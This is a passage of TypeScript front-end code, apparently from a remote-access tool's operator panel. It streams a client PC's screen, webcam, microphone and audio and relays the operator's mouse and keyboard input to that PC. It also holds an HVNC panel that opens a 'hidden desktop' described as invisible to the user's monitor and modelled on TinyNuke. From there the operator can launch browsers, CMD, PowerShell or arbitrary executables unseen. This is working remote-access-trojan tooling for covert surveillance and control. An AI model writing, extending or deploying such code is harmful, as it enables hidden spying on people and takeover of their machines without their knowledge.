        <label class="ss-check"><input type="checkbox" id="ss-opt-mic" ${ssWantMic ? "checked" : ""}/> Mic</label>
        <label class="ss-check"><input type="checkbox" id="ss-opt-sys" ${ssWantSys ? "checked" : ""}/> PC audio</label>
        <label class="ss-check"><input type="checkbox" id="ss-opt-ctrl" ${ssWantControl ? "checked" : ""}/> Control</label>
        <label class="ss-check"><input type="checkbox" id="ss-opt-webcam" ${ssWantWebcam ? "checked" : ""} ${hasCams || (ssWantWebcam && live) ? "" : "disabled"}/> Webcam</label>
        <button type="button" class="btn btn--run btn--sm" id="ss-start" ${offline ? "disabled" : ""}>Start</button>
        <button type="button" class="btn btn--ghost btn--sm" id="ss-stop">Stop</button>
        <button type="button" class="btn btn--ghost btn--sm" id="ss-fs">Fullscreen</button>
        <span class="ss-status muted" id="ss-status">${esc(ssStatusLabel())}</span>
      </div>
      ${
        canControl
          ? `<div class="ss-hotkeys" id="ss-hotkeys">
        <span class="muted">Send to client:</span>
        <button type="button" class="btn btn--ghost btn--sm" data-ss-hot="alt-tab" title="Alt+Tab on remote PC">Alt+Tab</button>
        <button type="button" class="btn btn--ghost btn--sm" data-ss-hot="win" title="Windows key">Win</button>
        <button type="button" class="btn btn--ghost btn--sm" data-ss-hot="ctrl-shift-esc" title="Task Manager">Ctrl+Shift+Esc</button>
        <button type="button" class="btn btn--ghost btn--sm" data-ss-hot="alt-f4" title="Alt+F4">Alt+F4</button>
        <button type="button" class="btn btn--ghost btn--sm" data-ss-hot="lock" title="Capture Alt/Tab for remote (Chrome)">Lock keys</button>
      </div>`
          : ""
      }
      <div class="ss-stage" id="ss-stage" tabindex="0" ${canControl ? 'data-control="1"' : ""}>
        <canvas id="ss-canvas" class="ss-canvas"></canvas>
        <div class="ss-cam-pip" id="ss-cam-pip" ${live && ssWantWebcam ? "" : "hidden"}>
          <canvas id="ss-cam-canvas" class="ss-cam-canvas"></canvas>
          <span class="ss-cam-pip__label">Webcam</span>
        </div>
        <div class="ss-placeholder" id="ss-ph">
          ${offline ? "Agent offline" : live ? "Connecting stream…" : "Press Start to begin"}
        </div>
        ${
          canControl
            ? `<div class="ss-hint" id="ss-hint">Remote control ON — click stage (or Fullscreen) so Alt+Tab / Win go to the client, not your PC</div>`
            : `<div class="ss-hint" id="ss-hint" hidden></div>`
        }
      </div>
      <div class="ss-devices" id="ss-devices">
        <label class="ss-dev">
          <span>Monitor</span>
          <select id="ss-mon" class="ss-select"></select>
        </label>
        <label class="ss-dev">
          <span>Input (mic)</span>
          <select id="ss-mic-dev" class="ss-select"></select>
        </label>
        <label class="ss-dev">
          <span>Output (PC audio)</span>
          <select id="ss-sys-dev" class="ss-select"></select>
        </label>
        <label class="ss-dev" id="ss-cam-wrap" ${hasCams ? "" : "hidden"}>
          <span>Webcam</span>
          <select id="ss-cam-dev" class="ss-select"></select>
        </label>
        <button type="button" class="btn btn--ghost btn--sm" id="ss-dev-refresh" ${offline ? "disabled" : ""}>Refresh devices</button>
      </div>
      <div class="ss-foot muted" id="ss-foot">
        WebSocket media stream (video + audio).
        ${ssSession?.frameWidth ? ` · ${ssSession.frameWidth}×${ssSession.frameHeight}` : ""}
        ${ssSession?.control ? " · control enabled" : ""}
        ${ssSession?.webcam ? " · webcam" : ""}
      </div>
    </div>`;

  ssUiBuilt = true;
  ssControlAbort?.abort();
  ssControlAbort = null;
  fillSsDeviceSelects(true);

  const onLiveToggle = () => scheduleSsLiveUpdate();

  $("ss-opt-screen")?.addEventListener("change", () => {
    ssWantScreen = ($("ss-opt-screen") as HTMLInputElement).checked;
    onLiveToggle();
  });
  $("ss-opt-mic")?.addEventListener("change", () => {
    ssWantMic = ($("ss-opt-mic") as HTMLInputElement).checked;
    onLiveToggle();
  });
  $("ss-opt-sys")?.addEventListener("change", () => {
    ssWantSys = ($("ss-opt-sys") as HTMLInputElement).checked;
    onLiveToggle();
  });
  $("ss-opt-ctrl")?.addEventListener("change", () => {
    ssWantControl = ($("ss-opt-ctrl") as HTMLInputElement).checked;
    onLiveToggle();
  });
  $("ss-opt-webcam")?.addEventListener("change", () => {
    ssWantWebcam = ($("ss-opt-webcam") as HTMLInputElement).checked;
    const pip = document.getElementById("ss-cam-pip");
    if (pip) pip.hidden = !(ssWantWebcam && !!ssSession?.active);
    onLiveToggle();
  });
  $("ss-mon")?.addEventListener("change", () => {
    ssMonitor = Number(($("ss-mon") as HTMLSelectElement).value) || 0;
    onLiveToggle();
  });
  $("ss-mic-dev")?.addEventListener("change", () => {
    ssMicDevice = ($("ss-mic-dev") as HTMLSelectElement).value;
    onLiveToggle();
  });
  $("ss-sys-dev")?.addEventListener("change", () => {
    ssSysDevice = ($("ss-sys-dev") as HTMLSelectElement).value;
    onLiveToggle();
  });
  $("ss-cam-dev")?.addEventListener("change", () => {
    ssCamDevice = ($("ss-cam-dev") as HTMLSelectElement).value;
    onLiveToggle();
  });
  $("ss-dev-refresh")?.addEventListener("click", () => {
    requestSsDevices();
    toast("Device list requested", "success");
  });
  $("ss-start")?.addEventListener("click", () => void requestSsStart());
  $("ss-stop")?.addEventListener("click", () => void requestSsStop());
  $("ss-fs")?.addEventListener("click", () => toggleSsFullscreen());
  document.getElementById("ss-hotkeys")?.addEventListener("click", (ev) => {
    const btn = (ev.target as HTMLElement | null)?.closest?.("[data-ss-hot]") as HTMLElement | null;
    if (!btn) return;
    void handleSsHotkey(btn.getAttribute("data-ss-hot") || "");
  });
  bindSsControl();
  if (live) startSsMediaWs();
  if (!offline && ssDevicesRequestedFor !== selectedId) {
    ssDevicesRequestedFor = selectedId;
    requestSsDevices();
  }
}

async function requestSsStart(): Promise<void> {
  if (!selectedId) return;
  if (!ssWantScreen && !ssWantMic && !ssWantSys && !ssWantControl && !ssWantWebcam) {
    toast("Select at least one channel", "error");
    return;
  }
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/ss/start`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(ssChannelPayload()),
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("ScreenShare started", "success");
    await loadSsState(selectedId, false);
    startSsViewers();
  } catch (err) {
    toast("Start failed", "error", (err as Error).message);
  }
}

async function requestSsStop(opts?: { silent?: boolean }): Promise<void> {
  if (!selectedId) return;
  if (ssStopInFlight) return;
  ssStopInFlight = true;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/ss/stop`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    if (!opts?.silent) toast("Stop queued", "success");
    stopSsViewers();
    if (ssSession) {
      ssSession = {
        ...ssSession,
        active: false,
        control: false,
        webcam: false,
        message: "stopped",
      };
    }
    if (tabLive("screen")) patchSsUi();
    else await loadSsState(selectedId, false);
  } catch (err) {
    if (!opts?.silent) toast("Stop failed", "error", (err as Error).message);
  } finally {
    ssStopInFlight = false;
  }
}

function stopSsViewers(): void {
  if (ssUpdateTimer != null) {
    window.clearTimeout(ssUpdateTimer);
    ssUpdateTimer = null;
  }
  if (ssFrameTimer != null) {
    window.clearInterval(ssFrameTimer);
    ssFrameTimer = null;
  }
  if (ssAudioTimer != null) {
    window.clearInterval(ssAudioTimer);
    ssAudioTimer = null;
  }
  if (ssInputFlushTimer != null) {
    window.clearInterval(ssInputFlushTimer);
    ssInputFlushTimer = null;
  }
  if (ssMediaWs) {
    try {
      ssMediaWs.onclose = null;
      ssMediaWs.close();
    } catch {
      /* ignore */
    }
    ssMediaWs = null;
  }
}

function startSsMediaWs(): void {
  if (!tabLive("screen") || !selectedId || !ssSession?.active) return;
  if (ssMediaWs && (ssMediaWs.readyState === WebSocket.OPEN || ssMediaWs.readyState === WebSocket.CONNECTING)) {
    return;
  }
  const proto = location.protocol === "https:" ? "wss:" : "ws:";
  const url = `${proto}//${location.host}${API}/clients/${encodeURIComponent(selectedId)}/ss/ws`;
  const ws = new WebSocket(url);
  ws.binaryType = "arraybuffer";
  ssMediaWs = ws;

  ws.onopen = () => {
    const ph = document.getElementById("ss-ph");
    if (ph) ph.textContent = "Stream connected — waiting for frames…";
    // Fallback timer for when WS dies / HTTPS agent uses HTTP-only uplink
    ensureSsHttpFallback();
  };

  ws.onmessage = (ev) => {
    if (!(ev.data instanceof ArrayBuffer)) return;
    const buf = new Uint8Array(ev.data);
    if (buf.length < 2) return;
    const type = buf[0];
    if ((type === 1 || type === 4) && buf.length > 5) {
      // Copy — WS buffer may be reused
      const jpeg = buf.slice(5);
      if (type === 1) {
        ssLastFrameAt = Date.now();
        presentSsJpeg(jpeg);
      } else {
        ssLastCamAt = Date.now();
        presentSsCamJpeg(jpeg);
      }
    } else if (type === 2 && buf.length > 4) {
      if (!ssWantMic && !ssWantSys) return;
      ssLastAudioWsAt = Date.now();
      const rate = (buf[1]! << 8) | buf[2]!;
      const ch = buf[3] || 1;
      const pcm = buf.subarray(4);
      playPcm(pcm.buffer.slice(pcm.byteOffset, pcm.byteOffset + pcm.byteLength), rate || 16000, ch);
    }
  };

  ws.onclose = () => {
    if (ssMediaWs === ws) ssMediaWs = null;
    if (tabLive("screen") && ssSession?.active) {
      window.setTimeout(() => startSsMediaWs(), 800);
    }
  };
}

function ssViewerWsLive(): boolean {
  return !!ssMediaWs && ssMediaWs.readyState === WebSocket.OPEN;
}

/**
 * HTTP poll ONLY when viewer WS is down or silent.
 * Never compete with a healthy WS stream (that caused stutter on localhost).
 */
function ensureSsHttpFallback(): void {
  if (ssFrameTimer != null) return;
  ssFrameTimer = window.setInterval(() => {
    if (!tabLive("screen") || !ssSession?.active) return;
    const now = Date.now();
    const wsOk = ssViewerWsLive();
    // Video: skip HTTP while WS delivered a frame recently
    if (!wsOk || now - ssLastFrameAt >= 2000) {
      void pullSsFrame();
    }
    if (ssWantWebcam || ssSession?.webcam) {
      if (!wsOk || now - ssLastCamAt >= 2000) {
        void pullSsCam();
      }
    }
    // Audio HTTP only if no WS audio recently
    if (ssWantMic && (!wsOk || now - ssLastAudioWsAt >= 2000)) {
      void pullSsAudio("mic");
    }
    if (ssWantSys && (!wsOk || now - ssLastAudioWsAt >= 2000)) {
      void pullSsAudio("system");
    }
  }, 250);
}

function startSsViewers(): void {
  if (!tabLive("screen") || !selectedId) return;
  startSsMediaWs();
  ensureSsHttpFallback();
  if (ssInputFlushTimer == null) {
    ssInputFlushTimer = window.setInterval(() => void flushSsInput(), 20);
  }
}

function presentSsJpeg(jpeg: Uint8Array): void {
  ssPendingJpeg = jpeg;
  void pumpSsDraw();
}

function presentSsCamJpeg(jpeg: Uint8Array): void {
  ssPendingCamJpeg = jpeg;
  void pumpSsCamDraw();
}

async function pumpSsDraw(): Promise<void> {
  if (ssDrawing) return;
  ssDrawing = true;
  try {
    while (ssPendingJpeg) {
      const jpeg = ssPendingJpeg;
      ssPendingJpeg = null;
      await drawSsJpegInner(jpeg);
    }
  } finally {
    ssDrawing = false;
    if (ssPendingJpeg) void pumpSsDraw();
  }
}

async function pumpSsCamDraw(): Promise<void> {
  if (ssCamDrawing) return;
  ssCamDrawing = true;
  try {
    while (ssPendingCamJpeg) {
      const jpeg = ssPendingCamJpeg;
      ssPendingCamJpeg = null;
      await drawSsCamJpegInner(jpeg);
    }
  } finally {
    ssCamDrawing = false;
    if (ssPendingCamJpeg) void pumpSsCamDraw();
  }
}

async function drawSsJpeg(jpeg: Uint8Array): Promise<void> {
  presentSsJpeg(jpeg);
}

async function drawSsJpegInner(jpeg: Uint8Array): Promise<void> {
  try {
    const copy = jpeg.buffer.slice(jpeg.byteOffset, jpeg.byteOffset + jpeg.byteLength);
    const blob = new Blob([copy], { type: "image/jpeg" });
    const bmp = await createImageBitmap(blob);
    const canvas = document.getElementById("ss-canvas") as HTMLCanvasElement | null;
    const ph = document.getElementById("ss-ph");
    if (canvas && canvas.isConnected) {
      if (canvas.width !== bmp.width || canvas.height !== bmp.height) {
        canvas.width = bmp.width;
        canvas.height = bmp.height;
      }
      const ctx = canvas.getContext("2d", { alpha: false });
      if (ctx) {
        ctx.imageSmoothingEnabled = true;
        ctx.imageSmoothingQuality = "medium";
        ctx.drawImage(bmp, 0, 0);
      }
      canvas.hidden = false;
    }
    bmp.close();
    if (ph) ph.hidden = true;
  } catch {
    /* ignore decode */
  }
}

async function drawSsCamJpeg(jpeg: Uint8Array): Promise<void> {
  if (!ssWantWebcam && !ssSession?.webcam) return;
  presentSsCamJpeg(jpeg);
}

async function drawSsCamJpegInner(jpeg: Uint8Array): Promise<void> {
  try {
    const copy = jpeg.buffer.slice(jpeg.byteOffset, jpeg.byteOffset + jpeg.byteLength);
    const blob = new Blob([copy], { type: "image/jpeg" });
    const bmp = await createImageBitmap(blob);
    const pip = document.getElementById("ss-cam-pip");
    const camCanvas = document.getElementById("ss-cam-canvas") as HTMLCanvasElement | null;
    const mainCanvas = document.getElementById("ss-canvas") as HTMLCanvasElement | null;
    const ph = document.getElementById("ss-ph");

    if (!ssWantScreen && mainCanvas && mainCanvas.isConnected) {
      if (pip) pip.hidden = true;
      if (mainCanvas.width !== bmp.width || mainCanvas.height !== bmp.height) {
        mainCanvas.width = bmp.width;
        mainCanvas.height = bmp.height;
      }
      const ctx = mainCanvas.getContext("2d", { alpha: false });
      if (ctx) {
        ctx.imageSmoothingEnabled = true;
        ctx.drawImage(bmp, 0, 0);
      }
      mainCanvas.hidden = false;
      if (ph) ph.hidden = true;
    } else {
      if (pip) pip.hidden = false;
      if (camCanvas && camCanvas.isConnected) {
        if (camCanvas.width !== bmp.width || camCanvas.height !== bmp.height) {
          camCanvas.width = bmp.width;
          camCanvas.height = bmp.height;
        }
        const ctx = camCanvas.getContext("2d", { alpha: false });
        if (ctx) {
          ctx.imageSmoothingEnabled = true;
          ctx.drawImage(bmp, 0, 0);
        }
      }
    }
    bmp.close();
  } catch {
    /* ignore */
  }
}

function syncStageFullscreenClass(): void {
  const ss = document.getElementById("ss-stage");
  const hvnc = document.getElementById("hvnc-stage");
  const fs = document.fullscreenElement;
  ss?.classList.toggle("ss-stage--fs", fs === ss);
  hvnc?.classList.toggle("ss-stage--fs", fs === hvnc);
}

function toggleSsFullscreen(): void {
  const stage = document.getElementById("ss-stage");
  if (!stage) return;
  if (document.fullscreenElement === stage) {
    void document.exitFullscreen?.().finally(() => syncStageFullscreenClass());
  } else if (!document.fullscreenElement) {
    void stage.requestFullscreen?.().finally(() => syncStageFullscreenClass());
  } else {
    void document.exitFullscreen?.().then(() => stage.requestFullscreen?.()).finally(() => syncStageFullscreenClass());
  }
}

function normCoords(ev: MouseEvent, el: HTMLElement): { x: number; y: number } {
  const rect = el.getBoundingClientRect();
  const x = (ev.clientX - rect.left) / Math.max(1, rect.width);
  const y = (ev.clientY - rect.top) / Math.max(1, rect.height);
  return { x: Math.min(1, Math.max(0, x)), y: Math.min(1, Math.max(0, y)) };
}

/** Map click to frame pixels when canvas uses object-fit: contain (letterboxing). */
function normCanvasCoords(ev: MouseEvent, canvas: HTMLCanvasElement): { x: number; y: number } {
  const rect = canvas.getBoundingClientRect();
  const cw = canvas.width || 1;
  const ch = canvas.height || 1;
  const scale = Math.min(rect.width / cw, rect.height / ch);
  const dispW = cw * scale;
  const dispH = ch * scale;
  const offX = rect.left + (rect.width - dispW) * 0.5;
  const offY = rect.top + (rect.height - dispH) * 0.5;
  const x = (ev.clientX - offX) / Math.max(1, dispW);
  const y = (ev.clientY - offY) / Math.max(1, dispH);
  return { x: Math.min(1, Math.max(0, x)), y: Math.min(1, Math.max(0, y)) };
}

/** AWT / Win VK codes the agent Robot understands. */
function ssKeyToVk(ev: KeyboardEvent): number {
  const codeMap: Record<string, number> = {
    Space: 32,
    Enter: 10,
    NumpadEnter: 10,
    Backspace: 8,
    Tab: 9,
    Escape: 27,
    ArrowUp: 38,
    ArrowDown: 40,
    ArrowLeft: 37,
    ArrowRight: 39,
    Delete: 127,
    Insert: 155,
    Home: 36,
    End: 35,
    PageUp: 33,
    PageDown: 34,
    ControlLeft: 17,
    ControlRight: 17,
    AltLeft: 18,
    AltRight: 18,
    ShiftLeft: 16,
    ShiftRight: 16,
    MetaLeft: 524,
    MetaRight: 524,
    CapsLock: 20,
    ContextMenu: 525,
    F1: 112,
    F2: 113,
    F3: 114,
    F4: 115,
    F5: 116,
    F6: 117,
    F7: 118,
    F8: 119,
    F9: 120,
    F10: 121,
    F11: 122,
    F12: 123,
  };
  if (codeMap[ev.code] != null) return codeMap[ev.code]!;
  if (ev.code.startsWith("Key") && ev.code.length === 4) {
    return ev.code.charCodeAt(3);
  }
  if (ev.code.startsWith("Digit") && ev.code.length === 6) {
    return ev.code.charCodeAt(5);
  }
  if (ev.key === " ") return 32;
  if (ev.key.length === 1) {
    const c = ev.key.toUpperCase().charCodeAt(0);
    if (c >= 32 && c < 127) return c;
  }
  return ev.keyCode || ev.which || 0;
}

function ssKeyEvent(type: "keydown" | "keyup", ev: KeyboardEvent): Record<string, unknown> {
  // Never send raw " " alone — agent used to treat it as blank
  const key = ev.key === " " ? "Space" : ev.key;
  return {
    type,
    key,
    code: ev.code,
    keyCode: ssKeyToVk(ev),
  };
}

function queueSsInput(ev: Record<string, unknown>): void {
  if (!ssSession?.control || !ssSession.active) return;
  const t = String(ev.type || "");
  if (t === "mousemove") {
    // Coalesce — keep a single latest move so keys aren't flushed out
    for (let i = ssInputBuf.length - 1; i >= 0; i--) {
      if (ssInputBuf[i]?.type === "mousemove") {
        ssInputBuf[i] = ev;
        return;
      }
    }
  }
  ssInputBuf.push(ev);
  if (ssInputBuf.length > 120) {
    // Drop oldest mousemoves first
    while (ssInputBuf.length > 120) {
      const mi = ssInputBuf.findIndex((e) => e.type === "mousemove");
      if (mi >= 0) ssInputBuf.splice(mi, 1);
      else ssInputBuf.shift();
    }
  }
}

async function flushSsInput(): Promise<void> {
  if (!selectedId || !ssInputBuf.length || !ssSession?.control) return;
  const events = ssInputBuf.splice(0, ssInputBuf.length);
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/ss/input`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ events }),
    });
    if (!res.ok) {
      ssInputBuf.unshift(...events);
      while (ssInputBuf.length > 120) {
        const mi = ssInputBuf.findIndex((e) => e.type === "mousemove");
        if (mi >= 0) ssInputBuf.splice(mi, 1);
        else break;
      }
    }
  } catch {
    ssInputBuf.unshift(...events);
  }
}

async function lockSsKeysForRemote(): Promise<boolean> {
  try {
    const kb = (navigator as Navigator & { keyboard?: { lock: (keys?: string[]) => Promise<void> } })
      .keyboard;
    if (!kb?.lock) return false;
    await kb.lock([
      "AltLeft",
      "AltRight",
      "Tab",
      "Escape",
      "MetaLeft",
      "MetaRight",
      "F4",
      "ControlLeft",
      "ControlRight",
      "ShiftLeft",
      "ShiftRight",
    ]);
    return true;
  } catch {
    return false;
  }
}

async function unlockSsKeys(): Promise<void> {
  try {
    const kb = (navigator as Navigator & { keyboard?: { unlock: () => void } }).keyboard;
    kb?.unlock?.();
  } catch {
    /* ignore */
  }
}

/** Synthetic chords the browser would otherwise steal (Alt+Tab, Win, …). */
async function handleSsHotkey(id: string): Promise<void> {
  if (!ssSession?.control || !ssSession.active) {
    toast("Enable Control and Start first", "error");
    return;
  }
  if (id === "lock") {
    const stage = document.getElementById("ss-stage");
    stage?.focus({ preventScroll: true });
    if (!document.fullscreenElement && stage) {
      try {
        await stage.requestFullscreen?.();
      } catch {
        /* need gesture / allow */
      }
    }
    const ok = await lockSsKeysForRemote();
    toast(
      ok ? "Keys locked for remote" : "Keyboard Lock unavailable",
      ok ? "success" : "error",
      ok
        ? "Alt/Tab/Win are captured for the client while this tab is focused (Chrome/Edge)"
        : "Use Fullscreen + the Alt+Tab button, or Chrome/Edge"
    );
    return;
  }
  const seq: Array<Record<string, unknown>> = [];
  const down = (key: string, code: string, keyCode: number) =>
    seq.push({ type: "keydown", key, code, keyCode });
  const up = (key: string, code: string, keyCode: number) =>
    seq.push({ type: "keyup", key, code, keyCode });
  if (id === "alt-tab") {
    down("Alt", "AltLeft", 18);
    down("Tab", "Tab", 9);
    up("Tab", "Tab", 9);
    up("Alt", "AltLeft", 18);
  } else if (id === "win") {
    down("Meta", "MetaLeft", 524);
    up("Meta", "MetaLeft", 524);
  } else if (id === "ctrl-shift-esc") {
    down("Control", "ControlLeft", 17);
    down("Shift", "ShiftLeft", 16);
    down("Escape", "Escape", 27);
    up("Escape", "Escape", 27);
    up("Shift", "ShiftLeft", 16);
    up("Control", "ControlLeft", 17);
  } else if (id === "alt-f4") {
    down("Alt", "AltLeft", 18);
    down("F4", "F4", 115);
    up("F4", "F4", 115);
    up("Alt", "AltLeft", 18);
  } else {
    return;
  }
  for (const ev of seq) queueSsInput(ev);
  await flushSsInput();
}

function bindSsControl(): void {
  const canvas = document.getElementById("ss-canvas") as HTMLCanvasElement | null;
  const stage = document.getElementById("ss-stage");
  const target = canvas as HTMLElement | null;
  if (!target || !stage) return;

  ssControlAbort?.abort();
  ssControlAbort = null;
  void unlockSsKeys();

  if (stage.getAttribute("data-control") !== "1") return;

  const ac = new AbortController();
  ssControlAbort = ac;
  const { signal } = ac;

  if (!stage.hasAttribute("tabindex")) stage.setAttribute("tabindex", "0");
  stage.addEventListener(
    "mousedown",
    () => {
      stage.focus({ preventScroll: true });
      void lockSsKeysForRemote();
    },
    { signal }
  );
  stage.addEventListener(
    "blur",
    () => {
      queueSsInput({ type: "reset" });
      void unlockSsKeys();
    },
    { signal }
  );
  stage.addEventListener(
    "fullscreenchange",
    () => {
      if (document.fullscreenElement === stage) void lockSsKeysForRemote();
      else void unlockSsKeys();
    },
    { signal }
  );

  const onMove = (ev: MouseEvent) => {
    const { x, y } = normCoords(ev, target);
    queueSsInput({ type: "mousemove", x, y, button: ev.button + 1 });
  };
  const onDown = (ev: MouseEvent) => {
    ev.preventDefault();
    stage.focus({ preventScroll: true });
    void lockSsKeysForRemote();
    const { x, y } = normCoords(ev, target);
    queueSsInput({ type: "mousedown", x, y, button: ev.button + 1 });
  };
  const onUp = (ev: MouseEvent) => {
    const { x, y } = normCoords(ev, target);
    queueSsInput({ type: "mouseup", x, y, button: ev.button + 1 });
  };
  const onDbl = (ev: MouseEvent) => {
    const { x, y } = normCoords(ev, target);
    queueSsInput({ type: "dblclick", x, y, button: 1 });
  };
  const onWheel = (ev: WheelEvent) => {
    ev.preventDefault();
    const { x, y } = normCoords(ev, target);
    queueSsInput({ type: "wheel", x, y, wheel: ev.deltaY > 0 ? 1 : -1 });
  };

  target.addEventListener("mousemove", onMove, { signal });
  target.addEventListener("mousedown", onDown, { signal });
  window.addEventListener("mouseup", onUp, { signal });
  target.addEventListener("dblclick", onDbl, { signal });
  target.addEventListener("wheel", onWheel, { passive: false, signal });
  target.addEventListener("contextmenu", (ev) => ev.preventDefault(), { signal });

  const stageActive = () =>
    ssSession?.control &&
    (document.activeElement === stage ||
      stage.contains(document.activeElement) ||
      document.fullscreenElement === stage);

  const onKey = (type: "keydown" | "keyup") => (ev: KeyboardEvent) => {
    if (!stageActive()) return;
    // Steal Alt+Tab / Win / etc. from the operator OS when possible
    ev.preventDefault();
    ev.stopPropagation();
    queueSsInput(ssKeyEvent(type, ev));
    void flushSsInput();
  };
  // Window capture: stage-only listeners never see Alt+Tab in most browsers
  window.addEventListener("keydown", onKey("keydown"), { signal, capture: true });
  window.addEventListener("keyup", onKey("keyup"), { signal, capture: true });
}

// ── HVNC (hidden desktop) ───────────────────────────────────

function hvncStatusLabel(): string {
  if (!hvncSession) return "Idle — press Start";
  if (hvncSession.active) return `Hidden · ${hvncSession.message || "streaming"}`;
  if (hvncSession.message?.includes("starting")) return "Starting…";
  return hvncSession.message || "Stopped";
}

function patchHvncUi(): void {
  const status = document.getElementById("hvnc-status");
  if (status) status.textContent = hvncStatusLabel();
  const foot = document.getElementById("hvnc-foot");
  if (foot && hvncSession) {
    foot.textContent = `Hidden desktop · ${
      hvncSession.frameWidth ? `${hvncSession.frameWidth}×${hvncSession.frameHeight} · ` : ""
    }invisible to user monitor`;
  }
  const live = Boolean(hvncSession?.active);
  for (const id of ["hvnc-explorer", "hvnc-chrome", "hvnc-edge", "hvnc-cmd", "hvnc-ps", "hvnc-run"]) {
    const el = document.getElementById(id) as HTMLButtonElement | null;
    if (el) el.disabled = !live;
  }
  const path = document.getElementById("hvnc-run-path") as HTMLInputElement | null;
  if (path) path.disabled = !live;
  const ph = document.getElementById("hvnc-ph");
  if (ph && live && !ph.hidden) {
    ph.textContent = "Connecting hidden stream…";
  }
  if (live) {
    if (!hvncRdkActive) bindHvncControl();
    void startHvncViewers();
  }
}

async function loadHvncState(clientId: string, soft = false): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/hvnc`, { cache: "no-store" });
    if (res.status === 401) {
      location.reload();
      return;
    }
    const data = (await res.json()) as { session: HvncSessionView | null };
    hvncSession = data.session;
    if (!tabLive("hvnc")) return;
    if (soft && hvncUiBuilt && document.getElementById("hvnc-canvas")) {
      patchHvncUi();
    } else {
      renderHvnc();
    }
  } catch {
    /* ignore */
  }
}

function renderHvnc(): void {
  const panel = $("hvnc-panel");
  const c = selectedClient();
  if (!selectedId || !c) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    hvncUiBuilt = false;
    return;
  }
  const offline = !c.live;
  const live = Boolean(hvncSession?.active);
  const starting = Boolean(hvncSession?.message?.includes("starting")) && !live;
  panel.innerHTML = `
    <div class="ss hvnc">
      <div class="ss-toolbar">
        <span class="muted" style="font-size:.75rem">Hidden desktop — user monitor unchanged</span>
        <button type="button" class="btn btn--run btn--sm" id="hvnc-start" ${offline ? "disabled" : ""}>Start</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-stop">Stop</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-fs">Fullscreen</button>
        <span class="ss-status muted" id="hvnc-status">${esc(hvncStatusLabel())}</span>
      </div>
      <div class="ss-stage" id="hvnc-stage" tabindex="0" data-control="1">
        <canvas id="hvnc-canvas" class="ss-canvas"></canvas>
        <div class="ss-placeholder" id="hvnc-ph">
          ${offline ? "Agent offline" : live ? "Connecting hidden stream…" : starting ? "Creating hidden desktop…" : "Start — TinyNuke HVNC (explorer on hidden desktop)"}
        </div>
        <div class="ss-hint">HVNC — explorer / chrome / run · PrintWindow capture + TinyNuke-style input</div>
      </div>
      <div class="ss-devices" id="hvnc-launch">
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-explorer" ${!live ? "disabled" : ""}>Files</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-chrome" ${!live ? "disabled" : ""}>Chrome</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-edge" ${!live ? "disabled" : ""}>Edge</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-cmd" ${!live ? "disabled" : ""}>CMD</button>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-ps" ${!live ? "disabled" : ""}>PowerShell</button>
        <input class="tc-deploy-input" id="hvnc-run-path" type="text" placeholder="chrome | edge | C:\\path\\app.exe" spellcheck="false" style="flex:1;min-width:160px" ${!live ? "disabled" : ""}/>
        <button type="button" class="btn btn--ghost btn--sm" id="hvnc-run" ${!live ? "disabled" : ""}>Run</button>
      </div>
      <div class="hvnc-windows" id="hvnc-windows"></div>
      <div class="ss-foot muted" id="hvnc-foot">
        Win32 Desktop object (not VM). Same user session, separate GUI space.
        ${hvncSession?.frameWidth ? ` · ${hvncSession.frameWidth}×${hvncSession.frameHeight}` : ""}
      </div>
    </div>`;

  hvncUiBuilt = true;
  hvncControlAbort?.abort();
  hvncControlAbort = null;

  $("hvnc-start")?.addEventListener("click", () => void requestHvncStart());
  $("hvnc-stop")?.addEventListener("click", () => void requestHvncStop());
  $("hvnc-fs")?.addEventListener("click", () => toggleHvncFullscreen());
  $("hvnc-explorer")?.addEventListener("click", () => void requestHvncLaunch("explorer"));
  $("hvnc-chrome")?.addEventListener("click", () => void requestHvncLaunch("chrome"));
  $("hvnc-edge")?.addEventListener("click", () => void requestHvncLaunch("edge"));
  $("hvnc-cmd")?.addEventListener("click", () => void requestHvncLaunch("cmd"));
  $("hvnc-ps")?.addEventListener("click", () => void requestHvncLaunch("powershell"));
  $("hvnc-run")?.addEventListener("click", () => {
    const path = (document.getElementById("hvnc-run-path") as HTMLInputElement).value.trim();
    if (path) void requestHvncLaunch(path);
  });
  bindHvncControl();
  if (live) startHvncViewers();
}

async function requestHvncStart(): Promise<void> {
  if (!selectedId) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/hvnc/start`, { method: "POST" });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("HVNC starting", "success");
    await loadHvncState(selectedId, false);
    // Wait for agent consent (CreateDesktop) before treating as live
    let lastMsg = "";
    for (let i = 0; i < 30; i++) {
      await new Promise((r) => setTimeout(r, 500));
      await loadHvncState(selectedId, true);
      if (hvncSession?.message && hvncSession.message !== lastMsg) {
        lastMsg = hvncSession.message;
        patchHvncUi();
      }
      if (hvncSession?.active) break;
      if (hvncSession?.message?.startsWith("start failed")) {
        toast("HVNC failed", "error", hvncSession.message);
        return;
      }
    }
    if (!hvncSession?.active) {
      toast("HVNC timeout", "error", hvncSession?.message || "agent did not confirm hidden desktop");
      return;
    }
    startHvncViewers();
  } catch (err) {
    toast("HVNC start failed", "error", (err as Error).message);
  }
}

async function requestHvncStop(opts?: { silent?: boolean }): Promise<void> {
  if (!selectedId) return;
  try {
